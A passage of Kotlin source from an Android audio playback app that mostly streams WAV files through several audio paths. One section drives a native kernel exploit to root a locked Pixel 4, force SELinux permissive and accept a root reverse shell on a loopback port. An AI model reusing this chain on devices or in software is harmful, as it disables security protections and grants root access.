                    framesWritten += writePcm16Silence(wavSpec, sameFileDelayMillis) { buffer, byteCount ->
                        writeToAaudio(buffer, byteCount)
                    }
                }
            }

            if (!stopped) {
                waitForAaudioDrain(stream, framesWritten, wavSpec.sampleRate)
                Log.i(
                    LOG_TAG,
                    "AAudio stream complete file=${item.displayName} framesWritten=$framesWritten " +
                        "xRunCount=${stream.xRunCount()}"
                )
            }
        } finally {
            if (currentAaudioStream === stream) {
                currentAaudioStream = null
            }
            stream.close()
        }
    }

    private fun playPcmRepeatsWithRootAlsa(
        runId: Int,
        item: QueueItem,
        wavSpec: WavPcmSpec,
        sameFileDelayMillis: Long,
        forceStereoRouteAssist: Boolean,
        directAlsaPcmDevice: Int?
    ) {
        var profile = RootAlsaProfile.current(directAlsaPcmDevice)
        val physicalSpeaker = activePhysicalSpeaker
        physicalSpeaker?.takeUnless { it.applyAfterRouteAssist }?.let { profile = it.patch(profile) }
        if (profile.usesMmap) {
            require(wavSpec.sampleRate == 48000 && wavSpec.channelCount in 1..2) {
                "Pixel 10 ALSA mmap requires 48 kHz mono or stereo integer PCM"
            }
            val helper = Pixel10MmapHelper.prepare(context)
            profile = profile.copy(helperPath = helper.path, helperSha256 = helper.sha256)
        }
        val rootShell = resolveRootShell()
        val forceStereoPayload =
            wavSpec.channelCount == 1 &&
                (
                    profile.expectedDevice == "lavender" &&
                        profile.pcmDevice in setOf(4, 17) ||
                        profile.expectedDevice == "beyond1" &&
                        profile.pcmDevice == 1
                    )
        val aggregateWav = prepareRootAlsaAggregateWav(
            runId = runId,
            item = item,
            wavSpec = wavSpec,
            sameFileDelayMillis = sameFileDelayMillis,
            forceStereoPayload = forceStereoPayload
        )
        val routeAssistChannelCount = if (forceStereoRouteAssist || profile.usesMmap) 2 else wavSpec.channelCount
        val routeAssistChannelMask = if (forceStereoRouteAssist || profile.usesMmap) {
            AudioFormat.CHANNEL_OUT_STEREO
        } else {
            wavSpec.channelMask
        }
        val routeAssistLowLatency =
            profile.pcmDevice == 0 && profile.expectedDevice in setOf("b2q", "lavender")
        val routeAssistTrack = createSilentRouteAssistTrack(
            sampleRate = wavSpec.sampleRate,
            channelMask = routeAssistChannelMask,
            channelCount = routeAssistChannelCount,
            lowLatency = routeAssistLowLatency
        )
        currentRouteAssistTrack = routeAssistTrack
        currentRootAlsaProfile = profile
        var rootOutput = ""

        try {
            postPathStatus("Preparing: activating speaker route with a silent AudioTrack", runId)
            routeAssistTrack.play()
            val routeAssistThread = startSilentRouteAssistWriter(
                audioTrack = routeAssistTrack,
                sampleRate = wavSpec.sampleRate,
                channelCount = routeAssistChannelCount
            )
            currentRouteAssistThread = routeAssistThread
            Log.i(
                LOG_TAG,
                "ALSA route assist started payload=silence-only sampleRate=${wavSpec.sampleRate} " +
                    "channels=$routeAssistChannelCount forcedStereo=$forceStereoRouteAssist " +
                    "lowLatency=$routeAssistLowLatency"
            )
            Thread.sleep(ROOT_ALSA_ROUTE_STARTUP_MILLIS)
            if (stopped) return

            physicalSpeaker?.takeIf { it.applyAfterRouteAssist }?.let { speaker ->
                speaker.apply()
                profile = speaker.patch(profile)
                currentRootAlsaProfile = profile
            }
            postPathStatus(
                "Actual: Direct ALSA ${profile.apiLabel} / ${profile.pcmNode} / ${wavSpec.sampleRate} Hz",
                runId
            )
            var streamVerified = false
            val maxAttempts = maxOf(
                ROOT_ALSA_SHORT_COMPLETION_MAX_ATTEMPTS,
                profile.pcmOpenRetryCount + 1
            )
            for (attempt in 1..maxAttempts) {
                Log.i(
                    LOG_TAG,
                    "ALSA stream start profile=${profile.label} file=${item.displayName} " +
                        "repeats=${item.repeatCount} aggregate=${aggregateWav.absolutePath} " +
                        "attempt=$attempt/$maxAttempts"
                )
                val process = ProcessBuilder(
                    rootShell,
                    "-c",
                    profile.playbackCommand(aggregateWav.absolutePath)
                )
                    .redirectErrorStream(true)
                    .start()
                currentRootAlsaProcess = process

                val completed =
                    process.waitFor(ROOT_ALSA_PROCESS_TIMEOUT_SECONDS, TimeUnit.SECONDS)
                if (!completed) {
                    process.destroyForcibly()
                    process.waitFor(5, TimeUnit.SECONDS)
                    error("Direct ALSA root process timeout")
                }
                rootOutput = process.inputStream.bufferedReader().use { reader -> reader.readText() }
                currentRootAlsaProcess = null
                rootOutput.lineSequence()
                    .filter { line -> line.isNotBlank() }
                    .forEach { line -> Log.i(LOG_TAG, "ALSA root: $line") }

                val exitCode = process.exitValue()
                val shortCompletion =
                    isDirectAlsaShortCompletion(rootOutput, profile.pcmNode)
                val pcmOpenRetry =
                    attempt <= profile.pcmOpenRetryCount &&
                        isDirectAlsaPcmOpenFailure(rootOutput, profile.pcmNode)
                if (
                    (pcmOpenRetry || shortCompletion &&
                        attempt < ROOT_ALSA_SHORT_COMPLETION_MAX_ATTEMPTS) &&
                    !stopped
                ) {
                    val cleanupResult = runRootAlsaCleanup(profile)
                    Log.w(
                        LOG_TAG,
                        "ALSA PCM acquisition retry openFailure=$pcmOpenRetry " +
                            "file=${item.displayName} node=${profile.pcmNode} " +
                            "cleanupExit=${cleanupResult.first}"
                    )
                    postPathStatus(
                        if (pcmOpenRetry) "Retrying: waiting for the ALSA device to open"
                        else "Retrying: ALSA PCM ended early",
                        runId
                    )
                    Thread.sleep(
                        if (pcmOpenRetry) ROOT_ALSA_PCM_OPEN_RETRY_DELAY_MILLIS
                        else ROOT_ALSA_SHORT_COMPLETION_RETRY_DELAY_MILLIS
                    )
                    continue
                }

                directAlsaRuntimeFailure(rootOutput, profile.pcmNode, exitCode, profile.usesMmap)?.let { failure ->
                    error(failure)
                }
                streamVerified = true
                break
            }
            check(streamVerified) { "Direct ALSA stream was not verified" }
            postPathStatus(
                "Actual: Direct ALSA ${profile.apiLabel} / ${profile.pcmNode} / ${wavSpec.sampleRate} Hz",
                runId
            )
            Log.i(
                LOG_TAG,
                "ALSA stream complete file=${item.displayName} node=${profile.pcmNode} " +
                    "api=${profile.apiLabel} rootVerified=true"
            )
        } finally {
            currentRootAlsaProcess?.let { process ->
                if (process.isAlive) {
                    process.destroyForcibly()
                }
            }
            currentRootAlsaProcess = null

            if (currentRouteAssistTrack === routeAssistTrack) {
                currentRouteAssistTrack = null
            }
            releaseAudioTrack(routeAssistTrack)
            currentRouteAssistThread?.let { thread ->
                thread.interrupt()
                runCatching { thread.join(ROOT_ALSA_ROUTE_THREAD_JOIN_MILLIS) }
            }
            currentRouteAssistThread = null

            val cleanupResult = runRootAlsaCleanup(profile)
            Log.i(
                LOG_TAG,
                "ALSA final cleanup exit=${cleanupResult.first} output=${cleanupResult.second.trim()}"
            )
            currentRootAlsaProfile = null
            if (!aggregateWav.delete()) {
                Log.w(LOG_TAG, "ALSA aggregate cleanup could not delete ${aggregateWav.absolutePath}")
            }
        }
    }

    private fun prepareRootAlsaAggregateWav(
        runId: Int,
        item: QueueItem,
        wavSpec: WavPcmSpec,
        sameFileDelayMillis: Long,
        forceStereoPayload: Boolean
    ): File {
        require(
            wavSpec.audioFormat == WAV_FORMAT_PCM &&
                wavSpec.bitsPerSample in ROOT_ALSA_PASSTHROUGH_BITS
        ) {
            "Direct ALSA requires integer PCM 16/24/32-bit WAV for exact-format playback: " +
                "format=${wavSpec.audioFormat} bits=${wavSpec.bitsPerSample}"
        }
        require(wavSpec.dataSize % wavSpec.frameSize == 0L) {
            "WAV data is not frame-aligned"
        }
        if (forceStereoPayload) {
            require(wavSpec.channelCount == 1 && wavSpec.bitsPerSample == 16) {
                "Forced stereo Direct ALSA payload requires mono PCM16 source"
            }
        }
        val outputChannelCount = if (forceStereoPayload) 2 else wavSpec.channelCount
        val outputFrameSize = outputChannelCount * (wavSpec.bitsPerSample / 8)
        val signalFrames = wavSpec.dataSize / wavSpec.frameSize
        val delayFrames = delayMillisToFrameCount(sameFileDelayMillis, wavSpec.sampleRate)
        val proofTailFrames =
            delayMillisToFrameCount(ROOT_ALSA_PROOF_TAIL_MILLIS, wavSpec.sampleRate)
        val totalFrames =
            signalFrames * item.repeatCount +
                delayFrames * (item.repeatCount - 1).coerceAtLeast(0) +
                proofTailFrames
        val dataBytes = totalFrames * outputFrameSize
        require(dataBytes in 1..WAV_UINT32_MAX) {
            "Direct ALSA aggregate WAV is too large: $dataBytes bytes"
        }

        val directory = File(context.cacheDir, ROOT_ALSA_CACHE_DIRECTORY_NAME).apply { mkdirs() }
        val outputFile = File(directory, "${UUID.randomUUID()}.wav")
        try {
            FileOutputStream(outputFile).buffered().use { output ->
                output.writeIntegerPcmWavHeader(
                    sampleRate = wavSpec.sampleRate,
                    channelCount = outputChannelCount,
                    bitsPerSample = wavSpec.bitsPerSample,
                    dataBytes = dataBytes
                )
                var framesWritten = 0L
                repeat(item.repeatCount) { repeatIndex ->
                    if (stopped) return@repeat
                    val currentRepeat = repeatIndex + 1
                    postState(
                        PlaybackUiState.Playing(
                            currentUri = item.sourceUri,
                            currentDisplayName = item.displayName,
                            currentRepeat = currentRepeat,
                            totalRepeats = item.repeatCount
                        ),
                        runId = runId
                    )
                    Log.i(
                        LOG_TAG,
                        "ALSA repeat prepared file=${item.displayName} " +
                            "repeat=$currentRepeat/${item.repeatCount}"
                    )
                    framesWritten += writeRootAlsaPcmAudioData(
                        File(item.localPath),
                        wavSpec,
                        forceStereoPayload
                    ) { buffer, byteCount ->
                        output.write(buffer, 0, byteCount)
                    }

                    if (!stopped && currentRepeat < item.repeatCount && sameFileDelayMillis > 0L) {
                        postState(
                            PlaybackUiState.Waiting(
                                currentUri = item.sourceUri,
                                currentDisplayName = item.displayName,
                                nextRepeat = currentRepeat + 1,
                                totalRepeats = item.repeatCount
                            ),
                            runId = runId
                        )
                        framesWritten += writeExactPcmSilence(
                            wavSpec,
                            sameFileDelayMillis,
                            outputFrameSize
                        ) { buffer, byteCount ->
                            output.write(buffer, 0, byteCount)
                        }
                    }
                }
                framesWritten += writeExactPcmSilence(
                    wavSpec,
                    ROOT_ALSA_PROOF_TAIL_MILLIS,
                    outputFrameSize
                ) { buffer, byteCount ->
                    output.write(buffer, 0, byteCount)
                }
                check(framesWritten == totalFrames) {
                    "Direct ALSA aggregate frame mismatch: $framesWritten != $totalFrames"
                }
            }
        } catch (exception: Throwable) {
            outputFile.delete()
            throw exception
        }
        Log.i(
            LOG_TAG,
            "ALSA aggregate ready file=${item.displayName} frames=$totalFrames " +
                "bytes=$dataBytes sampleRate=${wavSpec.sampleRate} bits=${wavSpec.bitsPerSample} " +
                "channels=$outputChannelCount sourceChannels=${wavSpec.channelCount} " +
                "stereoDuplicated=$forceStereoPayload exactSourceEncoding=${!forceStereoPayload}"
        )
        return outputFile
    }

    private fun writeRootAlsaPcmAudioData(
        file: File,
        wavSpec: WavPcmSpec,
        forceStereoPayload: Boolean,
        writeBuffer: (ByteArray, Int) -> Unit
    ): Long {
        if (!forceStereoPayload) {
            return writeExactPcmAudioData(file, wavSpec, writeBuffer)
        }
        require(wavSpec.channelCount == 1 && wavSpec.bitsPerSample == 16)
        val inputBufferSize = (AUDIO_COPY_BUFFER_SIZE / 2).coerceAtLeast(1) * 2
        val inputBuffer = ByteArray(inputBufferSize)
        val stereoBuffer = ByteArray(inputBufferSize * 2)
        var framesWritten = 0L
        FileInputStream(file).use { input ->
            input.skipFully(wavSpec.dataOffset)
            var remainingBytes = wavSpec.dataSize
            while (remainingBytes > 0L && !stopped) {
                val bytesToRead = minOf(inputBufferSize.toLong(), remainingBytes).toInt()
                input.readFully(inputBuffer, bytesToRead)
                require(bytesToRead % 2 == 0) { "PCM16 mono data is not sample-aligned" }
                var inputOffset = 0
                var outputOffset = 0
                while (inputOffset < bytesToRead) {
                    val low = inputBuffer[inputOffset]
                    val high = inputBuffer[inputOffset + 1]
                    stereoBuffer[outputOffset] = low
                    stereoBuffer[outputOffset + 1] = high
                    stereoBuffer[outputOffset + 2] = low
                    stereoBuffer[outputOffset + 3] = high
                    inputOffset += 2
                    outputOffset += 4
                }
                writeBuffer(stereoBuffer, outputOffset)
                framesWritten += bytesToRead / 2
                remainingBytes -= bytesToRead.toLong()
            }
        }
        return framesWritten
    }

    private fun writeExactPcmAudioData(
        file: File,
        wavSpec: WavPcmSpec,
        writeBuffer: (ByteArray, Int) -> Unit
    ): Long {
        val bufferSize = (AUDIO_COPY_BUFFER_SIZE / wavSpec.frameSize) * wavSpec.frameSize
        if (bufferSize <= 0) error("Invalid wav frame size: ${wavSpec.frameSize}")

        val buffer = ByteArray(bufferSize)
        var framesWritten = 0L
        FileInputStream(file).use { input ->
            input.skipFully(wavSpec.dataOffset)
            var remainingBytes = wavSpec.dataSize
            while (remainingBytes > 0L && !stopped) {
                val bytesToRead = minOf(bufferSize.toLong(), remainingBytes).toInt()
                input.readFully(buffer, bytesToRead)
                if (bytesToRead % wavSpec.frameSize != 0) {
                    error("wav data is not aligned to frame size")
                }
                writeBuffer(buffer, bytesToRead)
                framesWritten += bytesToRead / wavSpec.frameSize
                remainingBytes -= bytesToRead.toLong()
            }
        }
        return framesWritten
    }

    private fun writeExactPcmSilence(
        wavSpec: WavPcmSpec,
        delayMillis: Long,
        outputFrameSize: Int = wavSpec.frameSize,
        writeBuffer: (ByteArray, Int) -> Unit
    ): Long {
        val silenceFrameCount = delayMillisToFrameCount(delayMillis, wavSpec.sampleRate)
        if (silenceFrameCount <= 0L) return 0L

        val framesPerBuffer = maxOf(1, AUDIO_COPY_BUFFER_SIZE / outputFrameSize)
        val silenceBuffer = ByteArray(framesPerBuffer * outputFrameSize)
        var remainingFrames = silenceFrameCount
        while (remainingFrames > 0L && !stopped) {
            val framesToWrite = minOf(framesPerBuffer.toLong(), remainingFrames).toInt()
            writeBuffer(silenceBuffer, framesToWrite * outputFrameSize)
            remainingFrames -= framesToWrite.toLong()
        }
        return silenceFrameCount - remainingFrames
    }

    private fun createSilentRouteAssistTrack(
        sampleRate: Int,
        channelMask: Int,
        channelCount: Int,
        lowLatency: Boolean
    ): AudioTrack {
        val minBufferSize = AudioTrack.getMinBufferSize(
            sampleRate,
            channelMask,
            AudioFormat.ENCODING_PCM_16BIT
        )
        if (minBufferSize <= 0) {
            error("Invalid silent route-assist buffer size: $minBufferSize")
        }
        val frameSize = channelCount * PCM_16BIT_BYTES_PER_SAMPLE
        val bufferSize = if (lowLatency) {
            minBufferSize
        } else {
            maxOf(minBufferSize, sampleRate * frameSize / 10)
        }
        val builder = AudioTrack.Builder()
            .setAudioAttributes(
                AudioAttributes.Builder()
                    .setUsage(AudioAttributes.USAGE_MEDIA)
                    .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                    .build()
            )
            .setAudioFormat(
                AudioFormat.Builder()
                    .setEncoding(AudioFormat.ENCODING_PCM_16BIT)
                    .setSampleRate(sampleRate)
                    .setChannelMask(channelMask)
                    .build()
            )
            .setBufferSizeInBytes(bufferSize)
            .setTransferMode(AudioTrack.MODE_STREAM)
        if (lowLatency) {
            builder.setPerformanceMode(AudioTrack.PERFORMANCE_MODE_LOW_LATENCY)
        }
        val audioTrack = builder.build()
        if (audioTrack.state != AudioTrack.STATE_INITIALIZED) {
            audioTrack.release()
            error("Silent route-assist AudioTrack initialization failed")
        }
        return audioTrack
    }

    private fun startSilentRouteAssistWriter(
        audioTrack: AudioTrack,
        sampleRate: Int,
        channelCount: Int
    ): Thread {
        val frameSize = channelCount * PCM_16BIT_BYTES_PER_SAMPLE
        val buffer = ByteArray(maxOf(1, sampleRate / 20) * frameSize)
        return Thread(
            {
                while (!stopped && currentRouteAssistTrack === audioTrack) {
                    val written = audioTrack.write(
                        buffer,
                        0,
                        buffer.size,
                        AudioTrack.WRITE_BLOCKING
                    )
                    if (written < 0) {
                        Log.e(LOG_TAG, "ALSA route-assist write failed: $written")
                        return@Thread
                    }
                }
            },
            "AudioRepeater-ALSA-route-assist"
        ).apply { start() }
    }

    private fun runRootAlsaCleanup(profile: RootAlsaProfile): Pair<Int, String> {
        return runCatching {
            val process = ProcessBuilder(resolveRootShell(), "-c", profile.cleanupCommand())
                .redirectErrorStream(true)
                .start()
            val completed = process.waitFor(ROOT_ALSA_CLEANUP_TIMEOUT_SECONDS, TimeUnit.SECONDS)
            if (!completed) {
                process.destroyForcibly()
                return@runCatching -1 to "timeout"
            }
            val output = process.inputStream.bufferedReader().use { reader -> reader.readText() }
            process.exitValue() to output
        }.getOrElse { exception ->
            -1 to (exception.message ?: exception.javaClass.simpleName)
        }
    }

    /**
     * Direct ALSA (init-hijack): obtains root on a locked Pixel 4 via the
     * CVE-2023-33107 init code-page hijack (native libs a2m_perm / a2m_s34) and
     * drives the verified TinyALSA helper through the root reverse shell that
     * connects back to 127.0.0.1:1337.
     */
    private fun playInitHijackQueue(
        runId: Int,
        items: List<QueueItem>,
        sameFileDelayMillis: Long,
        differentFileDelayMillis: Long
    ) {
        require(deviceSupportsInitAlsa()) {
            "Direct ALSA (init-hijack) requires the verified Pixel 4 build and kernel"
        }
        val profile = RootAlsaProfile.current(null)
        val workdir = File(context.filesDir, INIT_HIJACK_WORKDIR_NAME).apply { mkdirs() }
        prepareInitHijackSeedFiles(workdir)

        val server = ensureInitHijackServerSocket()
        val createdAggregates = mutableListOf<File>()

        // Disable the Play button immediately (even while we wait on the shell
        // lock / exploit), so repeated taps cannot start overlapping runs.
        items.firstOrNull()?.let { first ->
            postState(
                PlaybackUiState.Playing(
                    currentUri = first.sourceUri,
                    currentDisplayName = first.displayName,
                    currentRepeat = 1,
                    totalRepeats = first.repeatCount
                ),
                runId = runId
            )
        }

        // Serialize shell access: a Stop leaves the previous coroutine blocked
        // on the current file's tinyplay for a few seconds; the next Play waits
        // for it to unwind, then reuses the SAME root shell (no exploit re-run).
        synchronized(initHijackShellLock) {
            val session = acquireInitHijackShell(workdir, server, runId)
            try {
                postPathStatus("init-hijack: playing...", runId)

                items.forEachIndexed { itemIndex, item ->
                    if (stopped) return@forEachIndexed

                    val wavSpec = try {
                        parseWavPcmFile(File(item.localPath))
                    } catch (exception: Exception) {
                        throw IllegalArgumentException(
                            "Direct ALSA (init-hijack) supports only PCM WAV files: ${item.displayName}",
                            exception
                        )
                    }
                    val aggregate = prepareRootAlsaAggregateWav(
                        runId = runId,
                        item = item,
                        wavSpec = wavSpec,
                        sameFileDelayMillis = sameFileDelayMillis,
                        forceStereoPayload = false
                    )
                    createdAggregates.add(aggregate)
                    playInitHijackAggregate(session, profile, aggregate, item, wavSpec, runId)

                    if (!stopped && itemIndex < items.lastIndex) {
                        waitBeforeNext(
                            runId = runId,
                            delayMillis = differentFileDelayMillis,
                            nextItem = items[itemIndex + 1],
                            nextRepeat = 1
                        )
                    }
                }
                Log.i(
                    LOG_TAG,
                    "ALSA stream complete file=${items.joinToString { item -> item.displayName }} " +
                        "api=pcm_write rootVerified=true path=init-hijack"
                )
            } finally {
                // Keep the root shell alive for the next Play.
                createdAggregates.forEach { file -> runCatching { file.delete() } }
                val rootAlsaCache = File(context.cacheDir, ROOT_ALSA_CACHE_DIRECTORY_NAME)
                runCatching { rootAlsaCache.deleteRecursively() }
            }
        }
    }

    /**
     * Reuse the persistent init-hijack root shell if it is still alive, otherwise
     * run the exploit chain (permissive + init-hijack) and accept a fresh shell.
     */
    private fun acquireInitHijackShell(
        workdir: File,
        server: ServerSocket,
        runId: Int
    ): InitHijackSession {
        val existing = initHijackShell
        if (existing != null && existing.isAlive()) {
            Log.i(LOG_TAG, "A2M_INIT_HIJACK_REUSE existing root shell")
            return existing
        }
        existing?.close()
        initHijackShell = null

        Log.i(
            LOG_TAG,
            "ALSA init-hijack listener ready 127.0.0.1:$INIT_HIJACK_LISTEN_PORT"
        )
        if (isSelinuxPermissive()) {
            Log.i(LOG_TAG, "A2M_INIT_HIJACK_PERMISSIVE already permissive")
        } else {
            postPathStatus("init-hijack: applying SELinux permissive mode...", runId)
            val permissiveAcquired = waitForPermissiveWithRetry(runId, workdir)
            if (!permissiveAcquired) {
                error("init-hijack: SELinux permissive setup failed (retry while the device is idle)")
            }
            Log.i(LOG_TAG, "A2M_INIT_HIJACK_PERMISSIVE_OK")
        }

        var s34Attempt = 0
        var connected = false
        while (s34Attempt < INIT_HIJACK_S34_ATTEMPTS && !connected && !stopped) {
            s34Attempt += 1
            postPathStatus(
                "init-hijack: root shell attempt $s34Attempt/${INIT_HIJACK_S34_ATTEMPTS}...",
                runId
            )
            val s34Pid = ExploitNative.runInitHijack(workdir.absolutePath)
            Log.i(
                LOG_TAG,
                "A2M_INIT_HIJACK_S34 child pid=$s34Pid attempt=$s34Attempt"
            )
            connected = runCatching {
                val session = InitHijackSession()
                session.connect(workdir, server)
                initHijackShell = session
                true
            }.getOrElse { exception ->
                Log.w(
                    LOG_TAG,
                    "A2M_INIT_HIJACK_ACCEPT attempt $s34Attempt failed",
                    exception
                )
                false
            }
        }
        if (!connected) {
            error("init-hijack: root shell failed after ${INIT_HIJACK_S34_ATTEMPTS} attempts")
        }

        val session = checkNotNull(initHijackShell)
        val identity = session.verifyRoot()
        Log.i(LOG_TAG, "A2M_INIT_HIJACK_ROOT $identity")
        return session
    }

    /**
     * One persistent loopback listener on 127.0.0.1:1337 for the whole app
     * process. Reused across runs so we never have to re-bind (which can hit
     * EADDRINUSE from a leftover root-shell connection / TIME_WAIT). Closed on
     * stop/release; recreated on the next run.
     */
    private fun ensureInitHijackServerSocket(): ServerSocket {
        return InitHijackListenerHolder.acquire()
    }

    private fun prepareInitHijackSeedFiles(workdir: File) {
        File(workdir, "cand").writeText(INIT_HIJACK_SELINUX_STATE_PHYS_HEX)
        File(workdir, "attr").writeText(INIT_HIJACK_PTE_ATTR_INDEX_HEX)
    }

    private fun isSelinuxPermissive(): Boolean {
        return runCatching {
            File("/sys/fs/selinux/enforce").readText().trim() == "0"
        }.getOrDefault(false)
    }

    private fun waitForPermissiveWithRetry(runId: Int, workdir: File): Boolean {
        if (isSelinuxPermissive()) {
            Log.i(LOG_TAG, "A2M_INIT_HIJACK_PERMISSIVE already permissive")
            return true
        }
        var attempts = 0
        while (attempts < INIT_HIJACK_PERMISSIVE_ATTEMPTS && !stopped) {
            attempts += 1
            val pid = ExploitNative.applyPermissive(workdir.absolutePath)
            Log.i(
                LOG_TAG,
                "A2M_INIT_HIJACK_PERMISSIVE child pid=$pid attempt=$attempts"
            )
            postPathStatus("init-hijack: SELinux permissive attempt $attempts...", runId)
            val deadline =
                SystemClock.elapsedRealtime() + INIT_HIJACK_PERMISSIVE_TIMEOUT_MILLIS
            while (!stopped && SystemClock.elapsedRealtime() < deadline) {
                if (isSelinuxPermissive()) return true
                Thread.sleep(INIT_HIJACK_PERMISSIVE_POLL_MILLIS)
            }
            Log.w(
                LOG_TAG,
                "A2M_INIT_HIJACK_PERMISSIVE attempt $attempts timed out"
            )
        }
        return false
    }

    private fun playInitHijackAggregate(
        session: InitHijackSession,
        profile: RootAlsaProfile,
        aggregate: File,
        item: QueueItem,
        wavSpec: WavPcmSpec,
        runId: Int
    ) {
        val wavPath = aggregate.absolutePath
        Log.i(
            LOG_TAG,
            "ALSA init-hijack start profile=${profile.label} file=${item.displayName} " +
                "aggregate=$wavPath"
        )
        postPathStatus("Actual: Direct ALSA (init-hijack) / ${profile.pcmNode}", runId)

        val routeEnabled = session.sendCommand(
            profile.routeEnableCommand,
            INIT_HIJACK_COMMAND_TIMEOUT_MILLIS
        )
        Log.i(
            LOG_TAG,
            "A2M_ALSA_ROUTE_ENABLED ${routeEnabled.trim().lines().lastOrNull()}"
        )

        val playOutput = session.sendCommand(
            "$ROOT_ALSA_TINYPLAY_PATH ${shellQuote(wavPath)} " +
                "-D ${profile.card} -d ${profile.pcmDevice} -p ${profile.periodSize} " +
                "-n ${profile.periodCount}",
            INIT_HIJACK_TINYPLAY_TIMEOUT_MILLIS
        )
        if (
            playOutput.contains("Unable to open", ignoreCase = true) ||
            playOutput.contains("Error playing", ignoreCase = true)
        ) {
            error("init-hijack tinyplay reported a playback error")
        }
        check(playOutput.contains("Playing sample", ignoreCase = true)) {
            "init-hijack tinyplay did not confirm playback"
        }

        val routeDisabled = session.sendCommand(
            profile.routeDisableCommand,
            INIT_HIJACK_COMMAND_TIMEOUT_MILLIS
        )
        Log.i(
            LOG_TAG,
            "A2M_ALSA_ROUTE_DISABLED ${routeDisabled.trim().lines().lastOrNull()}"
        )
        Log.i(
            LOG_TAG,
            "A2M_ALSA_PCM_COMPLETE file=${item.displayName} node=${profile.pcmNode} " +
                "sampleRate=${wavSpec.sampleRate} bits=${wavSpec.bitsPerSample} " +
                "api=pcm_write rootVerified=true"
        )
    }

    /**
     * One accepted root reverse shell (from the init-hijack shellcode, in pid 1
     * context). All playback commands go through this TCP session with explicit
     * __A2M_RC_* markers so completion (and the shell's exit code) is detected.
     */
    private inner class InitHijackSession {
        private var socket: Socket? = null
        private var reader: BufferedReader? = null
        private var writer: OutputStream? = null
        private var markerId = 0

        fun connect(workdir: File, server: ServerSocket) {
            var accepted = 0
            val deadline = SystemClock.elapsedRealtime() + INIT_HIJACK_ACCEPT_TIMEOUT_MILLIS
            while (accepted < INIT_HIJACK_MAX_ACCEPTS && !stopped) {
                val remaining = deadline - SystemClock.elapsedRealtime()
                if (remaining <= 0L) {
                    throw IllegalStateException(
                        "init-hijack: root shell connection timed out " +
                            "(${INIT_HIJACK_ACCEPT_TIMEOUT_MILLIS}ms)"
                    )
                }
                val client = try {
                    server.accept()
                } catch (exception: java.net.SocketTimeoutException) {
                    continue
                } catch (exception: Exception) {
                    if (stopped) throw exception
                    throw IllegalStateException(
                        "init-hijack: failed to accept the root shell connection",
                        exception
                    )
                }
                accepted += 1
                client.soTimeout = INIT_HIJACK_COMMAND_TIMEOUT_MILLIS
                socket = client
                reader = client.getInputStream().bufferedReader()
                writer = client.getOutputStream()
                val identity = runCatching {
                    sendCommand("id", INIT_HIJACK_ID_PROBE_TIMEOUT_MILLIS)
                }.getOrNull()
                if (identity != null && identity.contains("uid=0(root)")) {
                    Log.i(
                        LOG_TAG,
                        "A2M_INIT_HIJACK_ACCEPT accepted#$accepted root=${identity.trim()}"
                    )
                    return
                }
                Log.w(
                    LOG_TAG,
                    "init-hijack connection #$accepted is not a root shell; closing"
                )
                runCatching { client.close() }
                socket = null
                reader = null
                writer = null
            }
            error("init-hijack: root shell connection failed after ${INIT_HIJACK_MAX_ACCEPTS} attempts")
        }

        /** True if the shell connection is still open and answers as root. */
        fun isAlive(): Boolean {
            val client = socket ?: return false
            if (client.isClosed || !client.isConnected) return false
            return runCatching {
                val output = sendCommand("echo A2M_ALIVE", INIT_HIJACK_ID_PROBE_TIMEOUT_MILLIS)
                output.contains("A2M_ALIVE")
            }.getOrDefault(false)
        }

        fun verifyRoot(): String {
            val output = sendCommand("id", INIT_HIJACK_COMMAND_TIMEOUT_MILLIS)
            check(output.contains("uid=0(root)")) {
                "init-hijack: root identity verification failed: $output"
            }
            return output.trim()
        }

        fun sendCommand(command: String, timeoutMillis: Int): String {
            val out = checkNotNull(writer) { "init-hijack: no shell connection" }
            val inReader = checkNotNull(reader) { "init-hijack: no shell connection" }
            val client = checkNotNull(socket) { "init-hijack: no shell connection" }
            val id = markerId++
            val collected = mutableListOf<String>()
            out.write("echo __A2M_RC_START__ $id\n".toByteArray(StandardCharsets.US_ASCII))
            out.write("$command\n".toByteArray(StandardCharsets.US_ASCII))
            out.write("echo __A2M_RC_END__ $id \$?\n".toByteArray(StandardCharsets.US_ASCII))
            out.flush()
            client.soTimeout = timeoutMillis
            val endPrefix = "__A2M_RC_END__ $id "
            while (!stopped) {
                val line = inReader.readLine() ?: break
                collected.add(line)
                val trimmed = line.trim()
                if (trimmed.startsWith(endPrefix)) {
                    val rc = trimmed.removePrefix(endPrefix).trim()
                    if (rc != "0") {
                        throw IllegalStateException(
                            "init-hijack shell command failed (rc=$rc): $command\n" +
                                collected.joinToString("\n")
                        )
                    }
                    return collected.joinToString("\n")
                }
            }
            throw IllegalStateException("init-hijack shell command timeout: $command")
        }

        fun close() {
            runCatching {
                writer?.write("exit\n".toByteArray(StandardCharsets.US_ASCII))
                writer?.flush()
            }
            runCatching { socket?.close() }
            socket = null
            reader = null
            writer = null
        }
    }

    private fun playWithMediaPlayerOnce(item: QueueItem) {
        Log.i(LOG_TAG, "MediaPlayer fallback start file=${item.displayName}")
        val completionLatch = CountDownLatch(1)
        val failure = AtomicReference<String?>(null)
        val mediaPlayer = MediaPlayer()
        currentMediaPlayer = mediaPlayer
        var effect: AttachedPlaybackEffect? = null
        try {
            mediaPlayer.setAudioAttributes(
                activeProcessing.audioAttributes()
            )
            mediaPlayer.setDataSource(item.localPath)
            mediaPlayer.setOnCompletionListener {
                Log.i(LOG_TAG, "MediaPlayer completion file=${item.displayName}")
                completionLatch.countDown()
            }
            mediaPlayer.setOnErrorListener { _, what, extra ->
                Log.e(LOG_TAG, "MediaPlayer error file=${item.displayName} what=$what extra=$extra")
                failure.set("MediaPlayer error what=$what extra=$extra")
                completionLatch.countDown()
                true
            }
            mediaPlayer.prepare()
            effect = attachMediaPlayerEffect(mediaPlayer.audioSessionId, item.localPath, activeProcessing.effects)
            val timeoutMillis = mediaPlayer.duration
                .takeIf { it > 0 }
                ?.toLong()
                ?.plus(MEDIA_PLAYER_COMPLETION_GRACE_MILLIS)
                ?: MEDIA_PLAYER_DEFAULT_TIMEOUT_MILLIS

            mediaPlayer.start()
            val route = activeRouting?.verify({ mediaPlayer.routedDevice }, { stopped })
            postPathStatus("Actual: MediaPlayer · $route · Effect: ${activeProcessing.effects.selection.label}", playbackRunId)
            val deadline = SystemClock.elapsedRealtime() + timeoutMillis
            while (!stopped) {
                val remainingMillis = deadline - SystemClock.elapsedRealtime()
                if (remainingMillis <= 0L) {
                    error("MediaPlayer completion timeout")
                }
                if (completionLatch.await(
